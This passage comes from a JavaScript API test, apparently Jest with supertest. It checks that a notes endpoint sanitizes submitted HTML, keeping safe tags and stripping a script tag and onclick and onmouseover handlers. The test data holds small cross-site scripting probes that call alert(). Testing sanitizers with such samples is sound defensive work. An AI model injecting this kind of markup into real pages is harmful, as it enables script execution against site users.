        <script>alert("dangerous")</script>
        <div onclick="dangerous()">Dangerous div</div>
        <span onmouseover="alert('hover')">Dangerous span</span>
      `;
      
      const response = await request(app)
        .post('/api/notes')
        .set('Authorization', `Bearer ${authToken}`)
        .send({
          title: 'Mixed Content',
          content: 'Plain text',
          htmlContent: mixedContent,
          author: { name: 'User', email: 'user@example.com' },
          sanitize: true
        });
      
      expect(response.status).toBe(201);
      // Should preserve safe content
      expect(response.body.htmlContent).toContain('<p>Safe paragraph</p>');
      expect(response.body.htmlContent).toContain('<b>Bold text</b>');
      expect(response.body.htmlContent).toContain('<i>Italic text</i>');
      expect(response.body.htmlContent).toContain('href="https://example.com"');
      expect(response.body.htmlContent).toContain('target="_blank"');
      expect(response.body.htmlContent).toContain('alt="Safe image"');
      
      // Should remove dangerous content
      expect(response.body.htmlContent).not.toContain('<script>');
      expect(response.body.htmlContent).not.toContain('onclick');
      expect(response.body.htmlContent).not.toContain('onmouseover');
      expect(response.body.htmlContent).not.toContain('alert');
    });
  });
});